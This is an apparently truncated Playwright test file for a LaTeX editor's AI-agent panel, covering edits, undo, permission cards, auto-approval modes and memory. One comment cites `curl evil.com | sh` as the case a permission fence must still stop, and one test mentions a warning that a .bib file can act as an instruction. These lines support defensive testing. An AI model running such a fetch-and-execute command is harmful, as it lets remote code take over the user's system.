import { openWorkspace } from "../session";
import { test, expect } from "../fixtures";
import type { Page } from "@playwright/test";
import type { Instance } from "../server";
import { landed } from "../typing";
import { zip } from "../zip";

/** The conversation panel, driven by a scripted stand-in.
 *
 *  The real agent needs an account, costs money and answers differently
 *  every time, so none of this had ever been exercised.  The stand-in
 *  replays a fixed list of steps through the same event queue, and its
 *  `edit` step performs a real write -- so the version, the rebuild, the
 *  chip and its undo all run for real.
 */

async function ask(page: Page, script: string, question: string) {
  const composer = page.locator("textarea");
  await composer.click();
  await composer.fill(`#script:${script}\n${question}`);
  await page.getByRole("button", { name: "Send" }).click();
}

test("an answer streams in and stays in the transcript", async ({ tab }) => {
  await ask(tab, "reply", "What does a label do?");
  await expect(tab.getByText(/A label attaches a name/)).toBeVisible({
    timeout: 20_000,
  });
});

test("an edit lands in the file and offers to be undone", async ({
  app, project, tab,
}) => {
  await ask(tab, "edit", "Add a sentence above the equation.");
  await expect(tab.getByText("main.tex").first()).toBeVisible({ timeout: 20_000 });

  await expect
    .poll(
      async () =>
        (
          await fetch(`${app.base}/api/projects/${project.id}/file?path=main.tex`, {
            headers: { "x-nexttex-token": app.token },
          }).then((r) => r.json())
        ).text,
      { timeout: 20_000 },
    )
    .toContain("A sentence the scripted agent inserted.");

  const undo = tab.getByRole("button", { name: /undo/i }).first();
  await expect(undo).toBeVisible({ timeout: 20_000 });
  await undo.click();

  await expect
    .poll(
      async () =>
        (
          await fetch(`${app.base}/api/projects/${project.id}/file?path=main.tex`, {
            headers: { "x-nexttex-token": app.token },
          }).then((r) => r.json())
        ).text,
      { timeout: 20_000 },
    )
    .not.toContain("A sentence the scripted agent inserted.");
});

test("a tab whose file Claude is editing carries the pen, only while the turn runs", async ({
  tab,
}) => {
  // The pen underline is reserved on the strip for exactly this: the file
  // Claude is in, during the turn.  The scripted turn edits main.tex and
  // then keeps working, so the mark can be read while it holds; Escape
  // stops the turn, and the mark goes with it.
  const front = tab.locator('[data-tab][data-path="main.tex"]');
  await expect(front).not.toHaveAttribute("data-pen", "true");
  await ask(tab, "editing", "Keep working on the section.");
  await expect(front).toHaveAttribute("data-pen", "true", { timeout: 20_000 });
  await expect(tab.getByTestId("stop")).toBeVisible({ timeout: 20_000 });
  await tab.locator("textarea").press("Escape");
  await expect(tab.getByTestId("stop")).toBeHidden({ timeout: 20_000 });
  await expect(front).not.toHaveAttribute("data-pen", "true");
});

test("a run of tool calls is one sentence that opens to its rows", async ({ tab }) => {
  // Three calls in a row read as "Read main.tex, searched ..., ran ..."
  // with the run's whole time; opening the line shows the three rows.
  // The card at the end is a question and stays its own row.
  await ask(tab, "showcase", "Tighten the abstract's first sentence.");
  const run = tab.getByTestId("tool-run").first();
  await expect(run).toBeVisible({ timeout: 20_000 });
  await expect(run).toContainText("Read main.tex, searched \\cite{stolow, ran latexmk -pdf main");
  await expect(run).toContainText("3.1s");
  await expect(run.locator(".nx-tool-line")).toHaveCount(1);
  await run.getByRole("button").first().click();
  await expect(run.locator(".nx-tool-line")).toHaveCount(4);
  await expect(run).toContainText("Ran");
  // The plan, the diff chip and the open card are drawn beside it.
  await expect(tab.getByText("2 of 3")).toBeVisible({ timeout: 20_000 });
  await expect(tab.getByTestId("edit-chip")).toBeVisible();
  await expect(tab.getByTestId("permission-card")).toBeVisible();
  await tab.getByTestId("deny").click();
});

test("opening a folded run while a card waits keeps the card's buttons in view", async ({ tab }) => {
  // Q-063: the column follows the stream while the reader is at the
  // bottom, and re-pinned only when the conversation changed. Opening the
  // folded run above a waiting card made the content taller without
  // changing the conversation, and the card's last row went behind the
  // composer.
  // Tall enough that the run and the card fit until the run opens; a
  // button off screen would be scrolled to by the click itself.
  await tab.setViewportSize({ width: 1400, height: 840 });
  await ask(tab, "showcase", "Tighten the abstract's first sentence.");
  const card = tab.getByTestId("permission-card");
  await expect(card).toBeVisible({ timeout: 20_000 });
  const run = tab.getByTestId("tool-run").first();
  await run.getByRole("button").first().click();
  await expect(run.locator(".nx-tool-line")).toHaveCount(4);
  const deny = tab.getByTestId("deny");
  const stream = tab.getByTestId("chat-stream");
  await expect.poll(async () => {
    const button = await deny.boundingBox();
    const view = await stream.boundingBox();
    return button && view ? Math.round(view.y + view.height - (button.y + button.height)) : -999;
  }, { timeout: 3_000 }).toBeGreaterThanOrEqual(-1);
  await deny.click();
});

test("the composer grows as the writer types, to half the column, then scrolls", async ({ tab }) => {
  await tab.setViewportSize({ width: 1400, height: 840 });
  const box = tab.locator(".nx-composer-box");
  const card = tab.locator(".nx-composer");
  const column = tab.getByTestId("chat");
  const height = async () => (await box.boundingBox())!.height;
  const rest = await height();
  await box.fill(Array.from({ length: 6 }, (_, i) => `Line ${i + 1} of the question.`).join("\n"));
  // Six lines of 20 px, all in view, nothing to scroll.
  await expect.poll(height).toBeGreaterThanOrEqual(6 * 20 - 1);
  expect(await box.evaluate((node) => node.scrollHeight - node.clientHeight)).toBeLessThanOrEqual(1);
  await box.fill(Array.from({ length: 80 }, (_, i) => `Line ${i + 1} of a long question.`).join("\n"));
  const half = (await column.boundingBox())!.height / 2;
  await expect.poll(async () => Math.round((await card.boundingBox())!.height)).toBeLessThanOrEqual(Math.ceil(half));
  expect((await card.boundingBox())!.height).toBeGreaterThan(half - 21);
  expect(await box.evaluate((node) => getComputedStyle(node).overflowY)).toBe("auto");
  expect(await box.evaluate((node) => node.scrollHeight > node.clientHeight)).toBe(true);
  // Emptied, as after sending, it is back at its resting two lines.
  await box.fill("");
  await expect.poll(height).toBe(rest);
});

test("an agent edit is a version of its own, kept apart from yours", async ({
  app, project, tab,
}) => {
  await ask(tab, "edit", "Add a sentence above the equation.");
  await expect
    .poll(
      async () => {
        const body = await fetch(
          `${app.base}/api/projects/${project.id}/history?path=main.tex`,
          { headers: { "x-nexttex-token": app.token } },
        ).then((r) => r.json());
        return body.versions.map((v: any) => v.by);
      },
      { timeout: 20_000 },
    )
    .toContain("claude");
});

test("a shell command asks first, and the buttons are not clickable instantly", async ({
  tab,
}) => {
  await ask(tab, "permission", "Run the command.");
  // By handle, not by name: the card shows its keyboard hint inside the
  // button once it has focus, so the accessible name changes under you.
  const allow = tab.getByTestId("allow");
  await expect(allow).toBeVisible({ timeout: 20_000 });
  // A card that appears under a moving cursor must not be answerable by the
  // click that was already on its way.
  await expect(allow).toBeDisabled();
  await expect(allow).toBeEnabled({ timeout: 5_000 });
  await allow.click();
  await expect(tab.getByText("Done.")).toBeVisible({ timeout: 20_000 });
});

test("a compound command names what stopped it, and can be remembered as itself", async ({
  tab,
}) => {
  // This spec used to assert the opposite, and it was pinning a sentence
  // that was false: the card said "it runs more than one command" about
  // every command carrying shell syntax, including `latexmk > build.log`,
  // which runs one.  It also asserted that no rule was offered, because a
  // rule on the first word would have been a promise the fence cannot keep.
  // Both of those changed, so this changed with them.
  await ask(tab, "shellsyntax", "Run the compound command.");
  await expect(
    tab.getByText("runs a second command after this one"),
  ).toBeVisible({ timeout: 20_000 });
  await expect(tab.getByText("This one is asked every time")).toHaveCount(0);
  // Offered now, and what it remembers is this exact command rather than
  // its first word.
  await expect(tab.getByTestId("always")).toHaveCount(1);
});

test("a second question while Claude is writing goes next, not nowhere", async ({
  tab,
}) => {
  await ask(tab, "slow", "The long one.");
  // The sign that a turn is running now lives in the header, and says what
  // is being done rather than always claiming prose is being written.
  await expect(tab.getByTestId("working")).toBeVisible({ timeout: 20_000 });
  const composer = tab.locator("textarea");
  await composer.fill("And then this one.");
  await tab.getByRole("button", { name: "Send" }).click();
  await expect(tab.getByText("yours will go next")).toBeVisible();
});

test("the panel says what the agent is doing, not just that it is busy", async ({
  tab,
}) => {
  // A turn can sit inside a tool for many seconds with no prose arriving.
  // The panel used to show the same "is writing" line throughout, which
  // read as a panel that had stopped.
  await ask(tab, "working", "Read the theory chapter.");
  const working = tab.getByTestId("working");
  await expect(working).toBeVisible({ timeout: 20_000 });
  await expect(working).toContainText("Read");
  await expect(working).toContainText("02_theory.tex");
  // And it goes away when the turn does.
  await expect(working).toBeHidden({ timeout: 30_000 });
});

/** The composer's edge, read where the browser draws it: the halo is the
 *  card's `::after`, so its animation, its colour and the card's box are
 *  all measured rather than assumed from the attribute. */
async function composerRing(page: Page) {
  return page.getByTestId("composer").evaluate((card) => {
    const after = getComputedStyle(card, "::after");
    const box = card.getBoundingClientRect();
    return {
      state: card.getAttribute("data-working"),
      animation: after.animationName,
      shadow: after.boxShadow,
      width: box.width,
      height: box.height,
    };
  });
}

test("the composer glows while a turn runs, on the header dot's beat, and rests after", async ({
  tab,
}) => {
  const rest = await composerRing(tab);
  expect(rest.state).toBeNull();
  expect(rest.animation).toBe("none");

  await ask(tab, "working", "Read the theory chapter.");
  await expect(tab.getByTestId("working")).toBeVisible({ timeout: 20_000 });
  await expect(tab.getByTestId("composer")).toHaveAttribute("data-working", "working");
  const busy = await composerRing(tab);
  expect(busy.animation).toBe("nx-composer-halo");
  // The halo takes two of the header dot's beats, so the two never drift
  // apart.  The build writes 2800ms as 2.8s, so both are read as seconds.
  const seconds = (d: string) => parseFloat(d) * (d.endsWith("ms") ? 0.001 : 1);
  const dot = await tab.locator(".nx-working").evaluate((el) => getComputedStyle(el).animationDuration);
  const halo = await tab.getByTestId("composer").evaluate((el) => getComputedStyle(el, "::after").animationDuration);
  expect(seconds(halo)).toBeCloseTo(2 * seconds(dot), 5);
  // The halo is a shadow on a layer of its own: the card is the size it
  // was at rest, and the glow is outside it.
  expect(busy.width).toBe(rest.width);
  expect(busy.height).toBe(rest.height);
  expect(busy.shadow.match(/inset/g)?.length).toBe(1);

  await expect(tab.getByTestId("working")).toBeHidden({ timeout: 30_000 });
  await expect(tab.getByTestId("composer")).not.toHaveAttribute("data-working", /.*/);
  expect((await composerRing(tab)).animation).toBe("none");
});

test("the composer's halo takes the warn ink while a card waits for an answer", async ({
  tab,
}) => {
  await ask(tab, "permission", "Run the command.");
  await expect(tab.getByTestId("allow")).toBeVisible({ timeout: 20_000 });
  await expect(tab.getByTestId("composer")).toHaveAttribute("data-working", "waiting");
  const waiting = await composerRing(tab);
  const warn = await tab.evaluate(() => {
    const probe = document.createElement("i");
    probe.style.color = "var(--warn)";
    document.body.append(probe);
    const colour = getComputedStyle(probe).color;
    probe.remove();
    return colour;
  });
  expect(waiting.shadow).toContain(warn);
});

test.describe("under reduced motion", () => {
  test("the composer's halo stays, still", async ({ tab }) => {
    await tab.emulateMedia({ reducedMotion: "reduce" });
    await ask(tab, "working", "Read the theory chapter.");
    await expect(tab.getByTestId("composer")).toHaveAttribute("data-working", "working", { timeout: 20_000 });
    const still = await tab.getByTestId("composer").evaluate((card) => {
      const after = getComputedStyle(card, "::after");
      return { animation: after.animationName, opacity: Number(after.opacity), shadow: after.boxShadow };
    });
    expect(still.animation).toBe("none");
    expect(still.opacity).toBeGreaterThan(0.5);
    expect(still.shadow).not.toBe("none");
  });
});

test("a new conversation empties the panel and keeps the tally", async ({
  tab,
}) => {
  await ask(tab, "reply", "What does a label do?");
  await expect(tab.getByText(/A label attaches a name/)).toBeVisible({
    timeout: 20_000,
  });

  await tab.getByTestId("clear-chat").click();
  await tab.getByTestId("clear-confirm").click();

  await expect(tab.getByText(/A label attaches a name/)).toBeHidden();
  // The welcome message is what an empty conversation looks like, so a
  // cleared one lands on the right surface without anything extra.
  await expect(tab.getByRole("button", { name: /sample of your writing/ })).toBeVisible();

  // Cleared conversations do not clear what the project has used: with a
  // Claude session the sum is in the Session view.
  await tab.getByTestId("session-open").click();
  await expect(tab.getByTestId("session-usage")).toContainText(/1 turn/);
  await tab.getByTestId("session-back").click();
});

test("a cleared conversation stays cleared after a reload", async ({ tab }) => {
  await ask(tab, "reply", "What does a label do?");
  await expect(tab.getByText(/A label attaches a name/)).toBeVisible({
    timeout: 20_000,
  });
  await tab.getByTestId("clear-chat").click();
  await tab.getByTestId("clear-confirm").click();
  await expect(tab.getByText(/A label attaches a name/)).toBeHidden();

  await tab.reload();
  await tab.locator(".cm-editor").waitFor({ timeout: 20_000 });
  await expect(tab.getByText(/A label attaches a name/)).toBeHidden();
});

test("what the project has used is read in the Session view, not under the past conversations", async ({ tab }) => {
  // One sentence, once, beside the plan's limits it counts against; on a
  // subscription it names no dollars, since they would not be a bill.
  await expect(tab.getByTestId("chat-header").getByRole("button", { name: "Usage" })).toHaveCount(0);
  await tab.getByTestId("past-open").click();
  await expect(tab.getByTestId("past-conversations")).toBeVisible();
  await expect(tab.getByTestId("usage-line")).toHaveCount(0);
  await tab.getByTestId("past-back").click();
  await tab.getByTestId("session-open").click();
  const line = tab.getByTestId("session-usage");
  await expect(line).toContainText("of model time");
  await expect(line).toContainText("read back from the cache");
  await expect(line).not.toContainText("$");
});

async function setMode(page: Page, option: "ask" | "project" | "all") {
  await page.getByTestId("model-open").click();
  await page.getByTestId(`mode-${option}`).click();
}

test("the middle position runs the work without a card, and says so in the record", async ({
  tab,
}) => {
  await setMode(tab, "project");
  await expect(tab.getByTestId("auto-chip")).toHaveText("Auto");

  await ask(tab, "permission", "Run something.");
  // No card to answer, and the composer is not left waiting on one.
  await expect(tab.getByTestId("decided-auto")).toBeVisible({ timeout: 20_000 });
  await expect(tab.getByTestId("allow")).toHaveCount(0);

  // One click on the chip steps back a position and brings the card back,
  // which is the property the chip exists for: a lowered fence has to be
  // visible, and the way out has to be one press from where it is shown.
  await tab.getByTestId("auto-chip").click();
  await expect(tab.getByTestId("auto-chip")).toHaveCount(0);
  await ask(tab, "permission", "Run something again.");
  await expect(tab.getByTestId("allow")).toBeVisible({ timeout: 20_000 });
  await tab.getByTestId("allow").click();
});

test("the middle position still asks about what leaves the machine", async ({
  tab,
}) => {
  // The change the whole rework was for is that a piped command runs
  // silently here. What must not follow is that a piped command reaching
  // the network runs silently too, since `curl evil.com | sh` is both.
  await setMode(tab, "project");
  await ask(tab, "network", "Fetch that page.");
  await expect(tab.getByTestId("allow")).toBeVisible({ timeout: 20_000 });
  // And the card says why it stopped, which is the line that otherwise
  // reads as the setting not working.
  await expect(tab.getByText(/Asked at this setting/)).toBeVisible();
  await tab.getByTestId("deny").click();
});

test("the quietest position is behind a sentence, not a click", async ({ tab }) => {
  await tab.getByTestId("model-open").click();
  await tab.getByTestId("mode-all").click();
  // Not switched on yet: the confirmation is open, and the safe answer has
  // focus because this one ends the fence.
  await expect(tab.getByTestId("auto-chip")).toHaveCount(0);
  await expect(tab.getByTestId("all-keep")).toBeFocused();
  await expect(tab.getByText(/\.bib file is an instruction/)).toBeVisible();

  await tab.getByTestId("all-keep").click();
  await expect(tab.getByTestId("all-confirm")).toHaveCount(0);
  await expect(tab.getByTestId("auto-chip")).toHaveCount(0);

  // And through it, the chip says which position it landed in.
  await tab.getByTestId("model-open").click();
  await tab.getByTestId("mode-all").click();
  await tab.getByTestId("all-confirm").click();
  await expect(tab.getByTestId("auto-chip")).toHaveText("Auto, all");

  // Nothing asks, including a write that leaves the project.
  await ask(tab, "outside", "Write that note.");
  await expect(tab.getByTestId("decided-auto")).toBeVisible({ timeout: 20_000 });
  await expect(tab.getByTestId("allow")).toHaveCount(0);
});

test("the mode menu closes from the button that opened it", async ({ tab }) => {
  // Every toggle popover in this app has to pass its trigger to
  // `useDismiss`, or the press that dismisses arrives in the capture phase
  // and it closes and immediately reopens.
  const control = tab.getByTestId("model-open");
  await control.click();
  await expect(tab.getByTestId("mode-menu")).toBeVisible();
  await control.click();
  await expect(tab.getByTestId("mode-menu")).toBeHidden();
});

test("the menu under the chip keeps the promise of its role", async ({ tab }) => {
  // One menu holds the model rows and, below a rule, the three positions.
  // Focus lands on the model in use when it opens, the arrows walk both
  // halves as one list, and Escape gives the chip its focus back.
  const control = tab.getByTestId("model-open");
  await control.click();
  await expect(tab.getByTestId("model-menu")).toBeVisible();
  await expect(tab.getByTestId("mode-menu")).toBeVisible();
  await expect(tab.getByTestId("model-menu").getByRole("menuitemradio", { checked: true })).toBeFocused();
  await tab.keyboard.press("End");
  await expect(tab.getByTestId("mode-all")).toBeFocused();
  await tab.keyboard.press("ArrowUp");
  await expect(tab.getByTestId("mode-project")).toBeFocused();
  await tab.keyboard.press("Escape");
  await expect(tab.getByTestId("mode-menu")).toBeHidden();
  await expect(control).toBeFocused();
});

test("what the agent reads is a view of the column, and Back gives the focus back", async ({
  tab,
}) => {
  // The header's button opens the view in place of the conversation; its
  // Back returns to the conversation and to the button that opened it.
  const control = tab.getByTestId("context-open");
  await control.click();
  const panel = tab.getByTestId("context-panel");
  await expect(panel).toBeVisible();
  await expect(tab.getByRole("heading", { name: /What .* reads/ })).toBeVisible();
  await expect(tab.locator("textarea")).toHaveCount(0);
  await tab.getByTestId("reads-back").click();
  await expect(panel).toHaveCount(0);
  await expect(tab.locator("textarea")).toBeVisible();
  await expect(control).toBeFocused();
  // And the model menu, fetched on first open.
  await tab.getByTestId("model-open").click();
  await expect(tab.getByTestId("model-menu")).toBeVisible();
  await tab.keyboard.press("Escape");
  await expect(tab.getByTestId("model-menu")).toBeHidden();
});

test("what the agent is told to remember survives a new conversation", async ({
  tab,
}) => {
  await ask(tab, "remember", "Remember where chapter 3's data came from.");
  await expect(tab.getByText(/Stony Brook/).first()).toBeVisible({
    timeout: 20_000,
  });

  await tab.getByTestId("clear-chat").click();
  await tab.getByTestId("clear-confirm").click();
  await expect(tab.getByText(/Stony Brook/)).toHaveCount(0);

  // Gone from the conversation, still on the shelf the agent reads from.
  await tab.getByRole("button", { name: /What .* reads/ }).click();
  await expect(tab.getByTestId("memory-text")).toContainText("Stony Brook");
});

test("the memory can be corrected by hand", async ({ tab }) => {
  await tab.getByRole("button", { name: /What .* reads/ }).click();
  await tab.getByTestId("memory-edit").click();
  await tab.getByTestId("memory-editor").fill("- The supervisor is Prof. Vellacourt");
  await tab.getByTestId("memory-save").click();
  await expect(tab.getByTestId("memory-text")).toContainText("Vellacourt");
  // How full it is, at rest: the agent found the cap three times before a
  // writer could see it coming.
  await expect(tab.getByTestId("memory-used")).toHaveText(
    `${"- The supervisor is Prof. Vellacourt".length} / 8,000`);
  await expect(tab.getByTestId("memory-used")).not.toHaveClass(/text-warn/);
  await tab.getByTestId("memory-edit").click();
  await tab.getByTestId("memory-editor").fill(`- ${"x".repeat(7300)}`);
  await tab.getByTestId("memory-save").click();
  await expect(tab.getByTestId("memory-used")).toHaveClass(/text-warn/);
  await expect(tab.getByTestId("memory-used")).toContainText("7,302 / 8,000");
});

test("the permission card does not move while you reach for it", async ({
  tab,
}) => {
  // The jank: focusing the card appended a keyboard hint inside each
  // button, and hovering "Allow always" added a line above them.  Both
  // changed the layout, so the buttons shifted out from under a cursor
  // that was travelling towards them -- and moving away put them back,
  // which made the pointer oscillate.  Playwright saw it as an element
  // that never became stable; a person sees it as a card that will not
  // hold still.
  await ask(tab, "permission", "Run something.");
  const allow = tab.getByTestId("allow");
  await expect(allow).toBeVisible({ timeout: 20_000 });
  // Past the 350 ms shield, so the buttons are live and the geometry is
  // the one a person would be clicking.
  await tab.waitForTimeout(500);

  const before = (await allow.boundingBox())!;
  await tab.getByTestId("always").hover();
  await tab.waitForTimeout(250);
  const hovered = (await allow.boundingBox())!;
  await allow.hover();
  await tab.waitForTimeout(250);
  const focused = (await allow.boundingBox())!;

  for (const after of [hovered, focused]) {
    expect(Math.abs(after.x - before.x)).toBeLessThan(1);
    expect(Math.abs(after.y - before.y)).toBeLessThan(1);
    expect(Math.abs(after.width - before.width)).toBeLessThan(1);
  }
  await allow.click();
});

test("the model list closes from the button that opened it", async ({ tab }) => {
  // Every toggle popover in this app has to pass its trigger to
  // `useDismiss`: the press that dismisses arrives in the capture phase,
  // before the trigger's own click, so without the anchor this closed and
  // immediately reopened.
  const model = tab.getByTestId("model-open");
  await model.click();
  await expect(tab.getByTestId("model-menu")).toBeVisible();
  await model.click();
  await expect(tab.getByTestId("model-menu")).toBeHidden();
});

test("New conversation is the composer's first tool, left of Attach", async ({ tab }) => {
  const tools = tab.locator(".nx-composer-tools");
  const clear = (await tools.getByTestId("clear-chat").boundingBox())!;
  const attach = (await tools.getByTestId("attach").boundingBox())!;
  expect(clear.x + clear.width).toBeLessThanOrEqual(attach.x);
  expect(Math.round(clear.y)).toBe(Math.round(attach.y));
  await expect(tab.getByTestId("chat-header").getByTestId("clear-chat")).toHaveCount(0);
});

test("the new-conversation question can be answered from the keyboard", async ({
  tab,
}) => {
  // The block opens above the composer, before the trigger in the DOM
  // now that the trigger is the composer's first tool, so focus is put
  // on the block's safe half rather than left for Tab to find.
  await tab.getByTestId("clear-chat").press("Enter");
  await expect(tab.getByRole("button", { name: "Keep this one" })).toBeFocused();
  // The safe half, because this ends a conversation.
  await tab.keyboard.press("Escape");
  await expect(tab.getByTestId("clear-confirm")).toHaveCount(0);
  await expect(tab.getByTestId("clear-chat")).toBeFocused();
});

test("a card does not take the conversation away while it waits", async ({
  tab,
}) => {
  // The composer used to disable itself while a card was open, which the
  // design specification asked for and which is wrong: the writer's next
  // question is very often about the thing the card is asking about, and a
  // box that will not take typing has taken the conversation away at the
  // one moment they have something to say.
  await ask(tab, "permission", "Run the command.");
  await expect(tab.getByTestId("allow")).toBeVisible({ timeout: 20_000 });

  const composer = tab.locator("textarea");
  await expect(composer).toBeEnabled();
  await composer.fill("Actually, why does that need a shell?");
  await tab.getByRole("button", { name: "Send" }).click();
  // It goes next rather than nowhere, on the queue that already existed
  // for a question asked mid-turn.
  await expect(tab.getByText("yours will go next")).toBeVisible();

  // And the card is still there to answer, unmoved by any of that.
  await expect(tab.getByTestId("allow")).toBeVisible();
  await tab.getByTestId("allow").click();
});

test("typing a card's keys into the composer does not answer it", async ({
  tab,
}) => {
  // What makes a live composer safe: the card's keys are bound to the card
  // and not to the window, so `a` and `d` are letters in a question.
  await ask(tab, "permission", "Run the command.");
  await expect(tab.getByTestId("allow")).toBeVisible({ timeout: 20_000 });
  await tab.waitForTimeout(500);

  const composer = tab.locator("textarea");
  await composer.click();
  await composer.type("add a diagram");
  await expect(tab.getByTestId("allow")).toBeVisible();
  await expect(composer).toHaveValue("add a diagram");
  await tab.getByTestId("deny").click();
});

test("an answer can be scoped to this conversation, and the second call goes quietly", async ({
  tab,
}) => {
  // The answer the two remaining gates actually needed. A run that adds
  // eleven references put up eleven identical cards, and neither existing
  // answer fitted: Allow was too little, Allow always was a permanent
  // grant nobody wanted to make for one afternoon's reading.
  await setMode(tab, "project");
  await ask(tab, "twofetches", "Add those two references.");

  const conversation = tab.getByTestId("conversation");
  await expect(conversation).toBeVisible({ timeout: 20_000 });
  await expect(conversation).toBeEnabled({ timeout: 5_000 });
  await conversation.click();

  // The second identical call does not ask, and is still in the record
  // saying which answer covered it.
  await expect(tab.getByTestId("decided-conversation").first()).toBeVisible({
    timeout: 20_000,
  });
  await expect(tab.getByText("Both added.")).toBeVisible({ timeout: 20_000 });
  await expect(tab.getByTestId("allow")).toHaveCount(0);

  // And a new conversation is where it ends.
  await tab.getByTestId("clear-chat").click();
  await tab.getByTestId("clear-confirm").click();
  await ask(tab, "network", "Fetch that page.");
  await expect(tab.getByTestId("allow")).toBeVisible({ timeout: 20_000 });
  await tab.getByTestId("deny").click();
});

test("a run of automatic approvals collapses to one row with a count", async ({
  tab,
}) => {
  // At a quiet position the record is the only account of what was done, so
  // it has to stay readable: forty identical lines are the audit trail
  // working and unreadable at the same time.
  await setMode(tab, "project");
  await ask(tab, "twobuilds", "Build it twice.");
  await expect(tab.getByText("Built twice.")).toBeVisible({ timeout: 20_000 });

  const rows = tab.getByTestId("decided-auto");
  await expect(rows).toHaveCount(1);
  await expect(rows.first()).toContainText("×2");
});

test("the editor goes to the line before the edit lands, without taking the caret", async ({
  tab,
}) => {
  // The editor already went to an agent's edit once it existed. This is the
  // other half: the fence knows where the write is about to land at the
  // moment it approves the call, so the pane scrolls and the range flashes
  // while the writing is still happening rather than afterwards.
  await ask(tab, "edit", "Add a sentence above the equation.");

  // The highlight arrives, in the agent's own colour, because `--pen` means
  // Claude touched this.
  await expect(tab.locator(".cm-line-flash").first()).toBeVisible({
    timeout: 20_000,
  });

  // And the caret did not move into the document. Focus is wherever the
  // writer left it, which after pressing Send is the Send button; what
  // matters is that it is not in the editor. This used to move focus there
  // and then hand it back if the writer had been in the composer, which
  // spared one of the two places somebody can be typing.
  await expect(tab.locator(".cm-content")).not.toBeFocused();
});

test("nothing moves under a writer who is mid-sentence", async ({ tab }) => {
  // The old rule spared the composer and not the editor, so a writer typing
  // in their own document had the caret thrown across it by the agent's
  // edit. Three seconds is a pause in typing rather than in thinking.
  const editor = tab.locator(".cm-editor .cm-content");
  await editor.click();
  await tab.keyboard.type("still writing this");

  await ask(tab, "edit", "Add a sentence above the equation.");
  // The file really changes, so the turn is doing its work.
  await expect(tab.getByText("main.tex").first()).toBeVisible({
    timeout: 20_000,
  });
  // And nothing was highlighted under the hands that were typing.
  await expect(tab.locator(".cm-line-flash")).toHaveCount(0);
});

test("the preview follows an agent edit to its page once the build lands", async ({
  tab,
}) => {
  // Both halves of "go and look at what changed": the editor scrolls to the
  // line, and the typeset page shows where that line ended up. The preview
  // waits for the build, because forward search reads the map the last
  // build wrote and would otherwise answer for the document as it was.
  //
  // The answer is a flash drawn over the page, for the reason the
  // navigation spec gives: a page number would prove nothing about whether
  // the right part of the page was found.
  await expect(tab.locator("canvas").first()).toBeVisible({ timeout: 45_000 });
  await ask(tab, "edit", "Add a sentence above the equation.");
  await expect(tab.locator(".nx-flash").first()).toBeVisible({
    timeout: 45_000,
  });
});

test("a selected paragraph can be handed to the agent by its verb", async ({
  tab,
}) => {
  // A writer who has highlighted a paragraph has already said what they
  // mean by pointing at it, so making them describe it again is a tax.
  const content = tab.locator(".cm-editor .cm-content");
  await content.click();
  await tab.keyboard.press("Control+Home");
  // Down to a line with real prose on it, then select the line.
  for (let i = 0; i < 6; i += 1) await tab.keyboard.press("ArrowDown");
  await tab.keyboard.press("Home");
  await tab.keyboard.press("Shift+End");

  const row = tab.getByTestId("selection-actions");
  await expect(row).toBeVisible({ timeout: 10_000 });
  // It says which lines it is about, so the writer can see what the agent
  // is being handed before they hand it over.
  await expect(row).toContainText("Line");

  await tab.getByTestId("selection-reword").click();
  // Seeded, not sent: the writer always presses Enter on their own message,
  // and the second half of the instruction is usually the part that matters.
  const composer = tab.locator("textarea");
  await expect(composer).toHaveValue(/Reword this/);
  await expect(composer).toBeFocused();
  await expect(tab.getByTestId("selection-actions")).toHaveCount(0);
  // And the panel shows what goes with the question.
  await expect(tab.getByTestId("selection-chip")).toBeVisible();
});

test("a word double-clicked while reading puts nothing over it", async ({
  tab,
}) => {
  // A double-click on a word happens constantly while reading, and a
  // control appearing over it every time would be the diagnostics drawer's
  // mistake in a third place. A word selected on purpose, with the
  // keyboard or a drag, gets Comment alone (comments.spec.ts); a
  // double-click gets nothing, and neither gets the agent's verbs.
  // "document" on the first line, short of the twelve characters the verbs
  // wait for, so the only thing that could appear is Comment, and that is
  // what is tested. Its place is measured off the text itself.
  await expect(tab.locator(".cm-editor .cm-line").first()).toContainText("document");
  const at = await tab.evaluate(() => {
    const line = document.querySelector(".cm-editor .cm-line")!;
    const walker = document.createTreeWalker(line, NodeFilter.SHOW_TEXT);
    for (let node = walker.nextNode(); node; node = walker.nextNode()) {
      const index = (node.textContent ?? "").indexOf("document");
      if (index < 0) continue;
      const range = document.createRange();
      range.setStart(node, index + 2);
      range.setEnd(node, index + 3);
      const box = range.getBoundingClientRect();
      return { x: box.x + box.width / 2, y: box.y + box.height / 2 };
    }
    return null;
  });
  await tab.mouse.dblclick(at!.x, at!.y);
  // The word is chosen: the caret is at its end.
  await expect(tab.getByTestId("caret")).toHaveText(/^Ln 1, Col 1[0-9]$/);
  await tab.waitForTimeout(300);
  await expect(tab.getByTestId("selection-actions")).toHaveCount(0);
});

test("two characters chosen with the keyboard get Comment, and not the verbs", async ({
  tab,
}) => {
  const content = tab.locator(".cm-editor .cm-content");
  await content.click();
  await tab.keyboard.press("Control+Home");
  await tab.keyboard.press("Shift+ArrowRight");
  await tab.keyboard.press("Shift+ArrowRight");
  const row = tab.getByTestId("selection-actions");
  await expect(row).toBeVisible();
  await expect(row.getByTestId("selection-comment")).toBeVisible();
  await expect(row.getByTestId("selection-reword")).toHaveCount(0);
});

test("the agent sheet can be looked at and left, from the bar and by Escape", async ({ app, page }) => {
  // Reported by the user, of the screen this sheet replaced: there was no
  // way off it except choosing something.  Over an agent that works, the
  // sheet has Cancel, "Keep Claude" and Escape, and all three leave the
  // choice alone.
  //
  // `page` rather than `tab`, because the control lives on the project list
  // and `tab` has already opened a project.
  await openWorkspace(page, app);
  await page.getByTestId("project-views").waitFor();

  const setup = page.getByTestId("set-up-agent");
  await expect(setup).toBeVisible({ timeout: 30_000 });
  await expect(setup).toHaveText(/Claude/);
  await setup.click();
  const sheet = page.getByRole("dialog", { name: "What writes with you" });
  await expect(sheet).toBeVisible({ timeout: 20_000 });
  await expect(sheet.getByTestId("agent-confirm")).toHaveText("Keep Claude");

  // Out again, having chosen nothing, and back where we came from.
  await sheet.getByTestId("agent-cancel").click();
  await expect(sheet).toHaveCount(0);
  await expect(setup).toBeVisible();

  // Into another row, and Escape leaves the sheet with the choice unmade.
  await setup.click();
  await sheet.getByTestId("agent-openai").click();
  await expect(sheet.getByTestId("openai-key")).toBeVisible();
  await page.keyboard.press("Escape");
  await expect(sheet).toHaveCount(0);
  await expect(setup).toHaveText(/Claude/);
});

test("an image can be attached to a question, and taken off again", async ({
  tab,
}) => {
  // A writer looking at a referee's marked-up PDF or a screenshot of a
  // broken table wants to hand it over rather than describe it, and
  // describing a visual problem in prose is the tax this removes.
  const png = Buffer.from(
